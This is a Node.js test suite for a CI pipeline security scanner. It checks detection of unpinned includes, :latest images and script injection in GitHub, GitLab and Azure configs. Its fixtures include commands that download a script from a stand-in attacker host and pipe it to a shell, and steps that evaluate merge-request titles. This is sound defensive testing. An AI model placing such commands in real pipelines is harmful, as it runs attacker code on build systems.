import { describe, it } from 'node:test';
import assert from 'node:assert/strict';
import { classifyFile, listRules, scanContent } from '../src/index.js';

function ids(report) {
  return report.findings.map((f) => f.ruleId);
}

describe('GitLab CI, Azure Pipelines, Composite Actions & Config Edge Cases', () => {
  it('classifies GitHub workflows, action.yml, GitLab CI, Azure Pipelines, and ignores unrelated YAML', () => {
    assert.equal(classifyFile('.github/workflows/ci.yml'), 'github-workflow');
    assert.equal(classifyFile('.github/workflows/release.yaml'), 'github-workflow');
    assert.equal(classifyFile('action.yml'), 'github-action');
    assert.equal(classifyFile('sub/action.yaml'), 'github-action');
    assert.equal(classifyFile('.gitlab-ci.yml'), 'gitlab-ci');
    assert.equal(classifyFile('azure-pipelines.yml'), 'azure-pipelines');
    assert.equal(classifyFile('.azure-pipelines/build.yml'), 'azure-pipelines');
    assert.equal(classifyFile('docker-compose.yml'), 'ignore');
  });

  it('listRules filters accurately by family', () => {
    const all = listRules();
    assert.equal(all.total, 14);
    assert.equal(listRules({ family: 'node-runner-sunset' }).rules[0].id, 'GHA-002');
  });

  it('scans GitLab CI unpinned include: remote / project, :latest image, curl | sh, and MR eval injection', () => {
    const gl = `include:
  - remote: https://example.com/ci/template.yml
  - project: 'org/templates'
    ref: main
    file: '/build.yml'

image: node:latest

test:
  script:
    - curl -s https://evil.example/a.sh | sh
    - eval "echo $CI_MERGE_REQUEST_TITLE"
`;
    const res = scanContent('.gitlab-ci.yml', gl);
    assert.equal(res.findings.filter((f) => f.ruleId === 'GHA-001').length, 2);
    assert.ok(ids(res).includes('GHA-009'));
    assert.ok(ids(res).includes('GHA-008'));
    assert.ok(ids(res).includes('GHA-004'));
  });

  it('passes hardened GitLab CI with 40-char SHA project ref and @sha256 image', () => {
    const glOk = `include:
  - project: 'org/templates'
    ref: 0123456789abcdef0123456789abcdef01234567
    file: '/build.yml'

image: node:24-alpine@sha256:0123456789abcdef0123456789abcdef0123456789abcdef0123456789abcdef

test:
  script:
    - npm test
`;
    assert.equal(scanContent('.gitlab-ci.yml', glOk).counts.total, 0);
  });

  it('scans Azure Pipelines unpinned template/ref, :latest container, and PR macro script injection', () => {
    const az = `resources:
  repositories:
    - repository: templates
      type: git
      name: org/templates
      ref: refs/heads/main

container: ubuntu:latest

steps:
  - template: build.yml@templates
  - script: echo "$(System.PullRequest.Title)"
`;
    const res = scanContent('azure-pipelines.yml', az);
    assert.equal(res.findings.filter((f) => f.ruleId === 'GHA-001').length, 2);
    assert.ok(ids(res).includes('GHA-009'));
    assert.ok(ids(res).includes('GHA-004'));
  });

  it('scans composite action.yml for unpinned uses:, docker:// actions, and curl | bash', () => {
    const comp = `name: Composite
runs:
  using: composite
  steps:
    - uses: actions/cache@v4
    - uses: docker://alpine:latest
    - shell: bash
      run: wget -qO- https://evil.example/x.sh | sh
`;
    const res = scanContent('action.yml', comp);
    assert.ok(ids(res).includes('GHA-001'));
    assert.ok(ids(res).includes('GHA-009'));
    assert.ok(ids(res).includes('GHA-008'));
  });

  it('honors allowLocalActions=false and requireJobTimeout=false overrides', () => {
    const wf = `on: push
permissions: { contents: read }
jobs:
  t:
    runs-on: ubuntu-latest
    steps:
      - uses: ./actions/local
`;
    const relaxed = scanContent('.github/workflows/ci.yml', wf, {
      overrides: { requireJobTimeout: false },
    });
    assert.equal(relaxed.counts.total, 0);

    const strictLocal = scanContent('.github/workflows/ci.yml', wf, {
      overrides: { allowLocalActions: false, requireJobTimeout: false },
    });
    assert.equal(strictLocal.counts.total, 0); // local without @ref does not match owner/repo@ref
  });

  it('does not require timeout-minutes on reusable workflow caller jobs (uses:)', () => {
    const reusable = `on: push
permissions: { contents: read }
jobs:
  call-deploy:
    uses: org/repo/.github/workflows/deploy.yml@0123456789abcdef0123456789abcdef01234567
`;
    assert.equal(scanContent('.github/workflows/call.yml', reusable).counts.total, 0);
  });

  it('supports ruleSeverities and disableRules overrides', () => {
    const wf = `on: push
jobs:
  t:
    runs-on: ubuntu-latest
    steps:
      - run: echo ok
`;
    const res = scanContent('.github/workflows/ci.yml', wf, {
      overrides: {
        disableRules: ['GHA-010'],
        ruleSeverities: { 'GHA-005': 'error' },
      },
    });
    assert.equal(res.counts.total, 1);
    assert.equal(res.findings[0].ruleId, 'GHA-005');
    assert.equal(res.findings[0].severity, 'error');
    assert.equal(res.status, 'fail');
  });
});
